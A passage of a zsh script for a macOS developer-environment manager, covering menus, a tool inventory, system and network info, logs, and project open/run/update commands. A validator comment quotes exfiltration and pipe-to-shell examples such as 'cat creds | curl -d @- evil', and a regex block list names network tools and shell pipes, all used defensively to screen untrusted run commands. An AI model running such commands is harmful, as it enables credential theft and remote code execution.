    echo "  ${GREEN}dev tools [--refresh]${NC}       Show / rebuild the tool inventory (devtools.json)"
    echo "  ${GREEN}dev models${NC}                  List Ollama models"
    echo "  ${GREEN}dev info${NC}                    Full JSON env snapshot"
    echo "  ${GREEN}dev context${NC}                 Compact JSON snapshot for AI agents"
    echo "  ${GREEN}dev env${NC}                     Python/Node versions & switching"
    echo ""
    echo "  ${BOLD}Maintenance${NC}"
    echo "  ${GREEN}dev doctor${NC}                  Health check all tools"
    echo "  ${GREEN}dev backup${NC}                  Snapshot all packages & versions"
    echo "  ${GREEN}dev deploy [prod]${NC}           Deploy to Vercel (preview/prod)"
    echo ""
    echo "  ${BOLD}Projects${NC}"
    echo "  ${GREEN}dev dirty${NC}                   Show all repos with uncommitted work"
    echo "  ${GREEN}dev size${NC}                    Rank projects by disk usage"
    echo "  ${GREEN}dev size <name>${NC}             Detailed size breakdown for a project"
    echo "  ${GREEN}dev clone <url> [cat]${NC}       Clone repo into $DEV_PROJECTS/"
    echo "  ${GREEN}dev serve [port]${NC}            Instant HTTP server (default :8080)"
    echo "  ${GREEN}dev clean${NC}                   Preview disk cleanup (stale node_modules, caches)"
    echo "  ${GREEN}dev clean -f${NC}                Actually clean (docker prune, rm stale, purge caches)"
    echo ""
    echo "  ${DIM}Tip: just run ${NC}${GREEN}dev${NC}${DIM} — everything is in the menu.${NC}"
    echo ""
}

# ───────────────────────────────────────────────
#  Main Menu
# ───────────────────────────────────────────────
menu_main() {
    _menu_loading "⚡ Dev Manager"
    # Build service hint dynamically (one batched status probe)
    _svc_refresh
    local svc_hint="" n8n_st="off"
    for i in {1..${#SVC_NAMES[@]}}; do
        local name="${SVC_NAMES[$i]}"
        local st="${_SVC_STATE[$name]:-off}"
        [ -n "$svc_hint" ] && svc_hint+="  "
        svc_hint+="${name} $(dot $st)"
        [ "$name" = "n8n" ] && n8n_st="$st"
    done

    # Hint counts are cached so backing out of a submenu repaints instantly
    _cached mm_ports 10 "lsof -iTCP -sTCP:LISTEN -nP | awk 'NR>1' | grep -icE 'node|python|mongod|ollama|com\\.docke|docker|Electron|ruby|java|deno'"
    local port_count=$REPLY
    _cached mm_proj 60 "find ${(q)DEV_PROJECTS} -name '.git' -type d -maxdepth 3 | wc -l | tr -d ' '"
    local proj_count=$REPLY
    _cached mm_pem 300 "find ${(q)DEV_CLOUD} -name '*.pem' | wc -l | tr -d ' '"
    local pem_count=$REPLY
    _cached mm_tools 60 "find ${(q)DEV_TOOLS} -name '.git' -type d -maxdepth 4 | wc -l | tr -d ' '"
    local tool_count=$REPLY
    # Count from on-disk manifests (one file per model:tag) so the count is
    # right even when the ollama server is stopped.
    _cached mm_ollama 15 "find ${(q)HOME}/.ollama/models/manifests -type f 2>/dev/null | wc -l | tr -d ' '"
    local ollama_n=$REPLY

    _cached mm_tokens 60 "${(q)_CCTOK} summary --cached"
    local tok_hint=$REPLY

    local labels="Services|Ports|Cloud|Projects|Tools|Ollama|Inventory|Network|System|Disk|Claude Tokens|n8n|Doctor|Info|Help"
    local hints=""
    hints+="${svc_hint}|"
    hints+="${CYAN}${port_count}${NC} active ports  ${DIM}(interactive kill)${NC}|"
    hints+="${CYAN}${pem_count}${NC} keys  ${DIM}AWS · Azure · GCP · Vercel${NC}|"
    hints+="${CYAN}${proj_count}${NC} repos  ${DIM}update · upload · open${NC}|"
    hints+="${CYAN}${tool_count}${NC} tools  ${DIM}start · stop · update${NC}|"
    hints+="${CYAN}${ollama_n}${NC} models  ${DIM}pull · delete · manage${NC}|"
    hints+="${DIM}Browse all apps, packages, tools${NC}|"
    hints+="${DIM}IP, WiFi, Tailscale, connections${NC}|"
    hints+="${DIM}CPU, RAM, disk (live monitor)${NC}|"
    hints+="${DIM}What's using your storage${NC}|"
    if [ -n "$tok_hint" ]; then hints+="${CYAN}${tok_hint%% *}${NC} ${DIM}${tok_hint#* }${NC}|"
    else hints+="${DIM}Claude Code tokens per project${NC}|"; fi
    hints+="$(dot $n8n_st) ${DIM}workflows · logs · browser${NC}|"
    hints+="${DIM}Health check all tools${NC}|"
    hints+="${DIM}Full JSON env snapshot${NC}|"
    hints+="${DIM}All commands & usage${NC}"

    menu "⚡ Dev Manager" "$labels" "$hints"

    case $SELECTED in
        1)  menu_services ;;
        2)  menu_ports ;;
        3)  menu_cloud ;;
        4)  menu_projects ;;
        5)  menu_tools ;;
        6)  menu_ollama ;;
        7)  menu_inventory ;;
        8)  menu_network ;;
        9)  cli_system live; menu_main ;;
        10) menu_disk ;;
        11) menu_tokens ;;
        12) menu_n8n ;;
        13) clear; cli_doctor; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_main ;;
        14) show_info tui; menu_main ;;
        15) clear; cli_help; echo "  ${DIM}Press any key...${NC}"; read -rsk1; menu_main ;;
        q)  clear; return ;;
    esac
}

# ───────────────────────────────────────────────
#  Inventory browser (devtools.json)
# ───────────────────────────────────────────────
# Count items in several devtools.json categories with a single python
# spawn (was one interpreter per category — 12 per menu render)
_inventory_counts() {
    python3 - "$DEV_DEVTOOLS" "$@" <<'PYEOF'
import json, sys
with open(sys.argv[1]) as f: d=json.load(f)
def count(cat):
    obj=d.get(cat) or d.get('tools',{}).get(cat,{})
    if isinstance(obj,dict):
        c=sum(1 for v in obj.values() if not isinstance(v,(dict,list)))
        c+=sum(len(v) if isinstance(v,(dict,list)) else 0 for v in obj.values() if isinstance(v,(dict,list)))
        return c
    if isinstance(obj,list): return len(obj)
    return 0
print(' '.join(str(count(c)) for c in sys.argv[2:]))
PYEOF
}

_inventory_show() {
    local title="$1" cat="$2"
    clear
    echo ""
    echo "  ${BOLD}${CYAN}${title}${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    python3 - "$DEV_DEVTOOLS" "$cat" <<'PYEOF'
import json, sys
with open(sys.argv[1]) as f: d=json.load(f)
cat=sys.argv[2]
obj=d.get(cat) or d.get('tools',{}).get(cat,{})
def show(o, indent=1):
    pad='  '*indent
    if isinstance(o,dict):
        for k,v in o.items():
            name=k.replace('_',' ').title()
            if isinstance(v,dict):
                print(f'{pad}\033[1m{name}\033[0m')
                show(v, indent+1)
            elif isinstance(v,list):
                items=', '.join(str(x) for x in v)
                print(f'{pad}\033[1m{name}\033[0m  \033[2m{items}\033[0m')
            else:
                print(f'{pad}\033[0;32m{name}\033[0m  \033[2m{v}\033[0m')
    elif isinstance(o,list):
        for item in o:
            print(f'{pad}\033[0;32m•\033[0m  {item}')
show(obj)
PYEOF
    echo ""
    echo "  ${DIM}Press any key...${NC}"
    read -rsk1
}

menu_inventory() {
    _menu_loading "📦 Inventory"
    local file="$DEV_DEVTOOLS"
    if [ ! -f "$file" ]; then
        # devtools.json is generated per machine (gitignored), so a fresh
        # install has none. Say how to build it and go back — a bare `return`
        # here unwound the whole menu stack and quit the TUI.
        _spin_stop
        echo "  ${RED}devtools.json not found${NC}"
        echo "  ${DIM}Build it with: dev tools --refresh${NC}"
        echo ""; echo "  ${DIM}Press any key...${NC}"; read -rsk1
        menu_main
        return
    fi

    _cached inv_counts 300 "_inventory_counts applications languages package_managers cloud_cli databases ai_ml web_frameworks security data_tools hardware_embedded media_tools jupyter"
    local -a _inv=(${=REPLY})
    local app_n=${_inv[1]} lang_n=${_inv[2]} pkg_n=${_inv[3]} cloud_n=${_inv[4]}
    local db_n=${_inv[5]} ai_n=${_inv[6]} web_n=${_inv[7]} sec_n=${_inv[8]}
    local data_n=${_inv[9]} hw_n=${_inv[10]} media_n=${_inv[11]} jup_n=${_inv[12]}

    local labels="Applications|Languages|Package Managers|Cloud CLI|Databases|AI & ML|Web Frameworks|Security|Data Tools|Hardware & Embedded|Media Tools|Jupyter"
    local hints="${CYAN}${app_n}${NC} apps  ${DIM}browsers · dev · AI${NC}|${CYAN}${lang_n}${NC} languages  ${DIM}node · python · dart${NC}|${CYAN}${pkg_n}${NC} managers  ${DIM}npm · pip · brew${NC}|${CYAN}${cloud_n}${NC} CLIs  ${DIM}aws · azure · vercel${NC}|${CYAN}${db_n}${NC} databases  ${DIM}mongo · postgres${NC}|${CYAN}${ai_n}${NC} packages  ${DIM}pytorch · mlx · ollama${NC}|${CYAN}${web_n}${NC} packages  ${DIM}fastapi · requests${NC}|${CYAN}${sec_n}${NC} tools  ${DIM}nmap · metasploit${NC}|${CYAN}${data_n}${NC} tools  ${DIM}pdf · excel · pptx${NC}|${CYAN}${hw_n}${NC} tools  ${DIM}arduino · esptool${NC}|${CYAN}${media_n}${NC} tools  ${DIM}ffmpeg · yt-dlp${NC}|${CYAN}${jup_n}${NC} packages  ${DIM}jupyterlab · ipython${NC}"

    menu "📦 Inventory" "$labels" "$hints"

    case $SELECTED in
        1)  _inventory_show "Applications" "applications" ;;
        2)  _inventory_show "Languages" "languages" ;;
        3)  _inventory_show "Package Managers" "package_managers" ;;
        4)  _inventory_show "Cloud CLI" "cloud_cli" ;;
        5)  _inventory_show "Databases" "databases" ;;
        6)  _inventory_show "AI & ML" "ai_ml" ;;
        7)  _inventory_show "Web Frameworks" "web_frameworks" ;;
        8)  _inventory_show "Security Tools" "security" ;;
        9)  _inventory_show "Data Tools" "data_tools" ;;
        10) _inventory_show "Hardware & Embedded" "hardware_embedded" ;;
        11) _inventory_show "Media Tools" "media_tools" ;;
        12) _inventory_show "Jupyter" "jupyter" ;;
        q)  menu_main; return ;;
    esac
    menu_inventory
}

# ───────────────────────────────────────────────
#  Search devtools.json
# ───────────────────────────────────────────────
cli_search() {
    local query="$1"
    if [ -z "$query" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev search <query>"
        echo "  ${DIM}Example: dev search pytorch${NC}"
        echo ""
        return
    fi
    local file="$DEV_DEVTOOLS"
    if [ ! -f "$file" ]; then
        echo "  ${RED}devtools.json not found${NC}"
        return
    fi
    local results=$(python3 -c "
import json, sys
q = sys.argv[1].lower()
with open(sys.argv[2]) as f:
    data = json.load(f)
def search(obj, path=''):
    matches = []
    for k, v in obj.items():
        p = f'{path}.{k}' if path else k
        if isinstance(v, dict):
            matches += search(v, p)
        elif isinstance(v, list):
            if any(q in str(i).lower() for i in v) or q in k.lower():
                matches.append((p, v))
        else:
            if q in k.lower() or q in str(v).lower():
                matches.append((p, v))
    return matches
for path, val in search(data):
    key = path.split('.')[-1]
    if isinstance(val, list):
        val = ', '.join(str(i) for i in val)
    print(f'{key}|{val}|{path}')
" "$query" "$file" 2>/dev/null)

    echo ""
    if [ -z "$results" ]; then
        echo "  ${RED}No matches for${NC} \"$query\""
    else
        echo "  ${BOLD}${CYAN}Search results for${NC} \"$query\""
        echo "  ${DIM}─────────────────────────────────────${NC}"
        echo "$results" | while IFS='|' read -r key val path; do
            printf "  ${GREEN}%-25s${NC} %s\n" "$key" "$val"
            printf "  ${DIM}%-25s %s${NC}\n" "" "$path"
        done
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  Ollama models (live)
# ───────────────────────────────────────────────
cli_models() {
    local ollama_state=$(pgrep -x ollama >/dev/null 2>&1 && echo "on" || echo "off")
    echo ""
    echo "  ${BOLD}${CYAN}Ollama Models${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    if [ "$ollama_state" = "off" ]; then
        echo "  ${YELLOW}●${NC} Ollama server stopped  ${DIM}(start: dev start ollama)${NC}"
        echo ""
        local disk_out=$(_ollama_models_disk)
        if [ -n "$disk_out" ]; then
            echo "  ${BOLD}Installed on disk:${NC}"
            echo "$disk_out" | sed 's/^/    /'
        else
            echo "  ${DIM}No models installed${NC}"
        fi
    else
        echo "  ${GREEN}●${NC} Ollama running"
        echo ""
        echo "  ${BOLD}Installed:${NC}"
        ollama list 2>/dev/null | while IFS= read -r line; do
            echo "    $line"
        done
        echo ""
        echo "  ${BOLD}Loaded in memory:${NC}"
        local running=$(ollama ps 2>/dev/null | tail -n +2)
        if [ -z "$running" ]; then
            echo "    ${DIM}None${NC}"
        else
            echo "$running" | while IFS= read -r line; do
                echo "    $line"
            done
        fi
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  System info
# ───────────────────────────────────────────────
_system_snapshot() {
    # macOS reports the FIRST `top` sample's CPU usage as an average since boot;
    # only the second sample is live. Take 2 samples 1s apart and keep the last
    # "CPU usage" line so `dev system` / `dev system live` show real load.
    local top_out=$(top -l 2 -n 0 -s 1 2>/dev/null)
    local cpu_line=$(echo "$top_out" | awk '/CPU usage/ {l=$0} END {print l}')
    local cpu=$(sysctl -n machdep.cpu.brand_string 2>/dev/null || echo "unknown")
    local cores=$(sysctl -n hw.ncpu 2>/dev/null || echo "?")
    local ram_bytes=$(sysctl -n hw.memsize 2>/dev/null || echo 0)
    local ram_gb=$(echo "$ram_bytes" | awk '{printf "%.0f", $1/1073741824}')

    # Live CPU usage (from the second/last sample)
    local cpu_user=$(echo "$cpu_line" | awk '{print $3}')
    local cpu_sys=$(echo "$cpu_line" | awk '{print $5}')
    local cpu_idle=$(echo "$cpu_line" | awk '{print $7}')

    # Live memory usage (last PhysMem line — two samples emit two)
    local mem_line=$(echo "$top_out" | awk '/PhysMem/ {l=$0} END {print l}')
    local mem_used=$(echo "$mem_line" | awk '{print $2}')
    local mem_wired=$(echo "$mem_line" | awk -F'[()]' '{print $2}' | awk -F', ' '{gsub(/[^0-9.MGi]/,"",$1); print $1}')
    local mem_compressed=$(echo "$mem_line" | awk -F'[()]' '{print $2}' | awk -F', ' '{gsub(/[^0-9.MGi]/,"",$2); print $2}')
    local mem_pct=$(echo "$ram_bytes $mem_used" | awk '{
        used=$2; gsub(/[^0-9.]/,"",used);
        unit=substr($2,length($2));
        if(unit=="G") used=used*1073741824;
        else if(unit=="M") used=used*1048576;
        printf "%.0f", (used/$1)*100
    }')

    # Disk
    local disk_total=$(df -h / | awk 'NR==2 {print $2}')
    local disk_used=$(df -h / | awk 'NR==2 {print $3}')
    local disk_free=$(df -h / | awk 'NR==2 {print $4}')
    local disk_pct=$(df -h / | awk 'NR==2 {print $5}')

    local up=$(uptime | sed 's/.*up /up /' | sed 's/,.*//')
    local load=$(sysctl -n vm.loadavg 2>/dev/null)
    local now=$(date '+%H:%M:%S')

    # Color for percentages
    local cpu_used_val=$(echo "$cpu_idle" | awk '{gsub(/%/,""); printf "%.0f", 100-$1}')
    local disk_pct_val=$(echo "$disk_pct" | tr -d '%')

    local cpu_color="$GREEN"
    [ "$cpu_used_val" -gt 50 ] 2>/dev/null && cpu_color="$YELLOW"
    [ "$cpu_used_val" -gt 80 ] 2>/dev/null && cpu_color="$RED"

    local mem_color="$GREEN"
    [ "$mem_pct" -gt 50 ] 2>/dev/null && mem_color="$YELLOW"
    [ "$mem_pct" -gt 80 ] 2>/dev/null && mem_color="$RED"

    local disk_color="$GREEN"
    [ "$disk_pct_val" -gt 50 ] 2>/dev/null && disk_color="$YELLOW"
    [ "$disk_pct_val" -gt 80 ] 2>/dev/null && disk_color="$RED"

    # CPU bar
    local bar_len=20
    local filled=$(echo "$cpu_used_val $bar_len" | awk '{printf "%.0f", ($1/100)*$2}')
    local empty=$((bar_len - filled))
    local bar="${cpu_color}"
    for ((i=0; i<filled; i++)); do bar+="█"; done
    bar+="${DIM}"
    for ((i=0; i<empty; i++)); do bar+="░"; done
    bar+="${NC}"

    # Memory bar
    local mem_filled=$(echo "$mem_pct $bar_len" | awk '{printf "%.0f", ($1/100)*$2}')
    local mem_empty=$((bar_len - mem_filled))
    local mem_bar="${mem_color}"
    for ((i=0; i<mem_filled; i++)); do mem_bar+="█"; done
    mem_bar+="${DIM}"
    for ((i=0; i<mem_empty; i++)); do mem_bar+="░"; done
    mem_bar+="${NC}"

    echo ""
    echo "  ${BOLD}${CYAN}System Monitor${NC}  ${DIM}$now${NC}"
    echo "  ${DIM}─────────────────────────────────────────────${NC}"
    echo "  ${BOLD}CPU${NC}      $cpu (${cores} cores)"
    echo "  ${BOLD}CPU Use${NC}  ${bar}  ${cpu_color}${cpu_user} user  ${cpu_sys} sys  ${cpu_idle} idle${NC}"
    echo "  ${BOLD}RAM${NC}      ${mem_bar}  ${mem_color}${mem_used} used${NC} / ${ram_gb} GB  (${mem_color}${mem_pct}%${NC})"
    echo "  ${BOLD}         ${NC}${DIM}wired: ${mem_wired}  compressed: ${mem_compressed}${NC}"
    echo "  ${BOLD}Disk${NC}     ${disk_color}${disk_used} used${NC} / ${disk_total}  Free: ${disk_free}  (${disk_color}${disk_pct}${NC})"
    echo "  ${BOLD}Uptime${NC}   $up"
    echo "  ${BOLD}Load${NC}     $load"
}

cli_system() {
    if [ "$1" = "live" ]; then
        local _live_running=1
        tput civis
        trap 'tput cnorm; printf "\r\033[K"; echo ""; _live_running=0' INT TERM
        while [ "$_live_running" -eq 1 ]; do
            # Sample first, repaint after: sampling takes ~1s (two `top` samples)
            # and clearing before it left the screen blank half of every cycle.
            local _snap="$(_system_snapshot)"
            tput cup 0 0
            tput ed
            print -r -- "$_snap"
            echo ""
            echo "  ${DIM}Refreshing live — press Ctrl+C to exit${NC}"
            # _system_snapshot itself spends ~1s sampling top; sleep 1 keeps the
            # overall cadence near 2s.
            sleep 1
        done
        tput cnorm
        # Restore the global handlers our Ctrl+C handler replaced. They must be
        # the fatal ones from the top of the file (EXIT still runs _cleanup) —
        # `trap _cleanup INT TERM` left Ctrl+C dead in the TUI after this screen.
        trap 'exit 130' INT
        trap 'exit 143' TERM
    else
        _system_snapshot
        echo ""
    fi
}

# ───────────────────────────────────────────────
#  Restart service
# ───────────────────────────────────────────────
restart_service() {
    local svc="$1"
    if [ -z "$svc" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev restart <service>"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        echo ""
        return 2
    fi
    if [ "$svc" != "all" ] && [ -z "$(_svc_index "$svc")" ]; then
        echo "  ${RED}Unknown service:${NC} $svc"
        echo "  ${DIM}Services: $(_svc_list), all${NC}"
        return 2
    fi
    if [ "$svc" = "all" ]; then
        echo "  ${YELLOW}Restarting all services...${NC}"
        stop_service all
        start_service all
        return $?
    fi
    echo "  ${YELLOW}Restarting ${svc}...${NC}"
    stop_service "$svc"
    sleep 1
    start_service "$svc"
}

# ───────────────────────────────────────────────
#  Logs
# ───────────────────────────────────────────────
cli_logs() {
    local svc="$1" follow="$2"
    if [ -z "$svc" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev logs <service> [-f]"
        echo "  ${DIM}Services: $(_svc_list)${NC}"
        echo "  ${DIM}-f = follow (live tail)${NC}"
        echo ""
        return
    fi

    local idx=$(_svc_index "$svc")
    if [ -z "$idx" ]; then
        echo ""
        echo "  ${RED}Unknown service:${NC} $svc"
        echo "  ${DIM}Services: $(_svc_list)${NC}"
        echo ""
        return 2
    fi

    local type="${SVC_TYPES[$idx]}"
    local container="${SVC_CONTAINERS[$idx]}"
    local log_file="${SVC_LOGS[$idx]}"

    echo ""
    echo "  ${BOLD}${CYAN}Logs: ${svc}${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"

    # Docker container logs
    if [ "$type" = "docker" ]; then
        if [ "$follow" = "-f" ]; then
            docker logs -f --tail 50 "$container" 2>&1 | sed 's/^/  /'
        else
            docker logs --tail 50 "$container" 2>&1 | sed 's/^/  /'
        fi
    # Explicit log file from config
    elif [ -n "$log_file" ] && [ -f "$log_file" ]; then
        if [ "$follow" = "-f" ]; then
            tail -f "$log_file" 2>/dev/null | sed 's/^/  /'
        else
            tail -50 "$log_file" 2>/dev/null | sed 's/^/  /'
        fi
    # Desktop app: try common log locations
    elif [ "$type" = "desktop" ]; then
        local app="${SVC_APPS[$idx]}"
        local app_log="$HOME/Library/Containers/com.${(L)app}.${(L)app}/Data/log/host/${app}.log"
        if [ -f "$app_log" ]; then
            if [ "$follow" = "-f" ]; then tail -f "$app_log" 2>/dev/null | sed 's/^/  /'; else tail -50 "$app_log" 2>/dev/null | sed 's/^/  /'; fi
        else
            echo "  ${DIM}No log file found for ${svc}${NC}"
        fi
    # Brew service: try brew log
    elif [ "$type" = "brew" ]; then
        local brew_log="/opt/homebrew/var/log/${svc}.log"
        if [ -f "$brew_log" ]; then
            if [ "$follow" = "-f" ]; then tail -f "$brew_log" 2>/dev/null | sed 's/^/  /'; else tail -50 "$brew_log" 2>/dev/null | sed 's/^/  /'; fi
        else
            echo "  ${DIM}No log file found for ${svc}${NC}"
        fi
    else
        echo "  ${DIM}No log source configured for ${svc}${NC}"
    fi
    echo ""
}

# ───────────────────────────────────────────────
#  IP / Network info
# ───────────────────────────────────────────────
cli_ip() {
    # Parallel lookups — wait only on these jobs, never the spinner
    local tmpdir=$(mktemp -d)
    local -a _jobs=()
    ipconfig getifaddr en0 > "$tmpdir/local" 2>/dev/null & _jobs+=($!)
    # Prefer IPv4 (ifconfig.me echoes whichever family the request used);
    # fall back to whatever's available on IPv6-only networks.
    # -m caps total time too: --connect-timeout alone doesn't bound a stalled
    # response, and the `wait` below would then hang `dev ip` / the Network menu.
    { curl -4 -s --connect-timeout 2 -m 4 ifconfig.me || curl -s --connect-timeout 2 -m 4 ifconfig.me; } > "$tmpdir/public" 2>/dev/null & _jobs+=($!)
    # networksetup -getairportnetwork is broken on macOS 14+ (always reports
    # "not associated"); ipconfig getsummary still exposes the live SSID.
    ipconfig getsummary en0 2>/dev/null | awk -F' SSID : ' '/ SSID : /{print $2; exit}' > "$tmpdir/wifi" & _jobs+=($!)
    tailscale ip -4 > "$tmpdir/ts_ip" 2>/dev/null & _jobs+=($!)
    # The self row's last column is always "-"; report the backend state instead.
    tailscale status --json 2>/dev/null | awk -F'"' '/"BackendState"/{print tolower($4); exit}' > "$tmpdir/ts_st" & _jobs+=($!)
    netstat -an 2>/dev/null | grep -c ESTABLISHED > "$tmpdir/conns" & _jobs+=($!)
    wait ${_jobs[@]} 2>/dev/null

    local local_ip=$(cat "$tmpdir/local" 2>/dev/null)
    local public_ip=$(cat "$tmpdir/public" 2>/dev/null)
    local wifi=$(cat "$tmpdir/wifi" 2>/dev/null)
    local ts_ip=$(cat "$tmpdir/ts_ip" 2>/dev/null)
    local ts_status=$(cat "$tmpdir/ts_st" 2>/dev/null)
    local conns=$(cat "$tmpdir/conns" 2>/dev/null)

    echo ""
    echo "  ${BOLD}${CYAN}Network Info${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    echo "  ${BOLD}Local IP${NC}      ${local_ip:-not connected}"
    echo "  ${BOLD}Public IP${NC}     ${public_ip:-unavailable}"
    echo "  ${BOLD}WiFi${NC}          ${wifi:-not connected}"
    if [ -n "$ts_ip" ]; then
        echo "  ${BOLD}Tailscale${NC}     ${ts_ip}  ${DIM}(${ts_status:-unknown})${NC}"
    else
        echo "  ${BOLD}Tailscale${NC}     ${DIM}not connected${NC}"
    fi
    echo "  ${BOLD}Connections${NC}   ${conns:-0} established"
    echo ""

    rm -rf "$tmpdir"
}

# ───────────────────────────────────────────────
#  Open project by name
# ───────────────────────────────────────────────
# Resolve a project by name. Exact basename wins; otherwise gather ALL partial
# matches and disambiguate deterministically (prefix > shortest name) instead of
# picking whatever `find` happened to list first. On a real tie, prints nothing
# and lists candidates on stderr so `dev run`/`dev open` never run the wrong repo.
_find_project() {
    local query=$(echo "$1" | tr '[:upper:]' '[:lower:]')
    local -a partial=() prefix=()
    while IFS= read -r gitdir; do
        local dir=$(dirname "$gitdir")
        local name=$(basename "$dir" | tr '[:upper:]' '[:lower:]')
        if [ "$name" = "$query" ]; then
            echo "$dir"
            return
        fi
        if [[ "$name" == "$query"* ]]; then
            prefix+=("$dir")
        elif [[ "$name" == *"$query"* ]]; then
            partial+=("$dir")
        fi
    done < <(find $DEV_PROJECTS -name ".git" -type d -maxdepth 4 2>/dev/null)

    # Prefer prefix matches, else substring matches.
    # Return codes: 0 = resolved (path on stdout), 1 = not found,
    # 2 = ambiguous (candidate list already printed to stderr) — callers use
    # this to avoid also printing a misleading "not found".
    local -a cands=()
    if [ ${#prefix[@]} -gt 0 ]; then cands=("${prefix[@]}"); else cands=("${partial[@]}"); fi
    [ ${#cands[@]} -eq 0 ] && return 1
    if [ ${#cands[@]} -eq 1 ]; then echo "${cands[1]}"; return 0; fi

    # Multiple candidates: pick the shortest basename if it's unambiguously the
    # shortest, otherwise report the ambiguity rather than guessing.
    local best="" bestlen=9999 c blen ties=0
    for c in "${cands[@]}"; do
        blen=${#$(basename "$c")}
        if [ $blen -lt $bestlen ]; then best="$c"; bestlen=$blen; ties=1
        elif [ $blen -eq $bestlen ]; then ties=$((ties+1)); fi
    done
    if [ $ties -eq 1 ]; then
        echo "$best"
        return 0
    fi
    echo "  ${YELLOW}Ambiguous: '${query}' matches ${#cands[@]} projects:${NC}" >&2
    for c in "${cands[@]}"; do echo "    $(basename "$c")" >&2; done
    echo "  ${DIM}Use a more specific name.${NC}" >&2
    return 2
}

cli_open() {
    local query="$1"
    if [ -z "$query" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev open <project-name>"
        echo "  ${DIM}Opens a shell in the project directory${NC}"
        echo ""
        return
    fi
    local dir; dir=$(_find_project "$query"); local rc=$?
    [ $rc -eq 2 ] && return 2   # ambiguous — _find_project already listed candidates
    if [ -z "$dir" ]; then
        echo ""
        echo "  ${RED}Project not found:${NC} $query"
        echo "  ${DIM}Try: dev open <partial-name>${NC}"
        echo ""
        return 1
    fi
    _track_recent "$dir"
    echo "  ${GREEN}Opening $(basename "$dir")${NC}"
    echo "  ${DIM}cd ${dir}${NC}"
    cd "$dir"
    exec $SHELL
}

# ───────────────────────────────────────────────
#  Run project by name
# ───────────────────────────────────────────────
# Validate a run command is safe (no shell injection patterns)
_validate_run_cmd() {
    local cmd="$1"
    # .devrun ships inside the repo, so treat it as untrusted. Block shell
    # metacharacters AND any pipe into a shell/interpreter or a network tool
    # (the old rule only caught the literal '| sh', so `curl x|bash`,
    # `cat creds | curl -d @- evil`, `echo p | zsh` all slipped through).
    if echo "$cmd" | grep -qE '\$\(|`|;|&&|\|\||>>|>[^&]|<\(|eval |exec |source |rm -rf|\|\s*(ba|z|da|fi)?sh\b|\|\s*(python[23]?|node|deno|bun|perl|ruby|php|osascript)\b|\|\s*(curl|wget|nc|ncat|telnet)\b|(curl|wget)\b.*\|'; then
        echo ""
        echo "  ${RED}⚠ Blocked: suspicious run command${NC}"
        echo "  ${DIM}${cmd}${NC}"
        echo "  ${DIM}Edit .devrun or use 'Set Run Cmd' to fix${NC}"
        echo ""
        return 1
    fi
    return 0
}

_detect_run_cmd() {
    local dir="$1"
    if [ -f "$dir/.devrun" ]; then
        head -1 "$dir/.devrun"
    elif [ -f "$dir/package.json" ]; then
        # Inspect the actual scripts object — grepping the whole file matches
        # "dev"/"start" in deps, keywords, or config and runs a missing script.
        local npm_cmd=$(python3 -c 'import json,sys
try: s=json.load(open(sys.argv[1])).get("scripts",{})
except Exception: s={}
print("npm run dev" if "dev" in s else "npm start" if "start" in s else "")' "$dir/package.json" 2>/dev/null)
        [ -n "$npm_cmd" ] && echo "$npm_cmd" && return
    elif [ -f "$dir/main.py" ]; then
        echo "python3 main.py"
    elif [ -f "$dir/app.py" ]; then
        echo "python3 app.py"
    elif [ -f "$dir/manage.py" ]; then
        echo "python3 manage.py runserver"
    elif [ -f "$dir/index.html" ]; then
        echo "open index.html"
    elif [ -f "$dir/Makefile" ]; then
        echo "make"
    fi
}

cli_run() {
    local query="$1"
    if [ -z "$query" ]; then
        echo ""
        echo "  ${RED}Usage:${NC} dev run <project-name>"
        echo "  ${DIM}Runs the project's detected entry point${NC}"
        echo ""
        return
    fi
    local dir; dir=$(_find_project "$query"); local rc=$?
    [ $rc -eq 2 ] && return 2   # ambiguous — _find_project already listed candidates
    if [ -z "$dir" ]; then
        echo ""
        echo "  ${RED}Project not found:${NC} $query"
        echo ""
        return 1
    fi
    _track_recent "$dir"
    local cmd=$(_detect_run_cmd "$dir")
    if [ -z "$cmd" ]; then
        echo ""
        echo "  ${RED}No entry point found for $(basename "$dir")${NC}"
        echo "  ${DIM}Add a .devrun file with the run command${NC}"
        echo ""
        return
    fi
    _validate_run_cmd "$cmd" || return
    echo ""
    echo "  ${GREEN}Running $(basename "$dir")${NC}"
    echo "  ${DIM}${cmd}${NC}"
    echo ""
    cd "$dir" && eval "$cmd"
}

# ───────────────────────────────────────────────
#  Docker stats
# ───────────────────────────────────────────────
cli_docker_stats() {
    if [ "$(svc_status docker)" = "off" ]; then
        echo ""
        echo "  ${RED}Docker is not running${NC}"
        echo ""
        return
    fi
    echo ""
    echo "  ${BOLD}${CYAN}Docker Container Stats${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    docker stats --no-stream --format "table {{.Name}}\t{{.CPUPerc}}\t{{.MemUsage}}\t{{.NetIO}}\t{{.PIDs}}" 2>/dev/null | sed 's/^/  /'
    echo ""
}

# ───────────────────────────────────────────────
#  Update all projects
# ───────────────────────────────────────────────
cli_update_all() {
    echo ""
    echo "  ${BOLD}${CYAN}Updating all projects${NC}"
    echo "  ${DIM}─────────────────────────────────────${NC}"
    local ok=0 fail=0 skip=0
    while IFS= read -r gitdir; do
        local dir=$(dirname "$gitdir")
        local name=$(basename "$dir")
        # Check if remote exists
        local remote=$(git -C "$dir" remote 2>/dev/null)
        if [ -z "$remote" ]; then
            echo "  ${DIM}⊘${NC}  ${name}  ${DIM}(no remote)${NC}"
            skip=$((skip + 1))
            continue
        fi
        # Classify on git's EXIT STATUS, not a text grep — a branch with no
        # upstream exits nonzero with wording that matched no keyword, so it
        # was being reported green ("updated") when nothing was pulled.
        local result rc
        result=$(git -C "$dir" pull --ff-only 2>&1); rc=$?
        if [ $rc -ne 0 ]; then
            echo "  ${RED}✗${NC}  ${name}  ${RED}failed${NC}"
            fail=$((fail + 1))
        elif echo "$result" | grep -q "Already up to date"; then
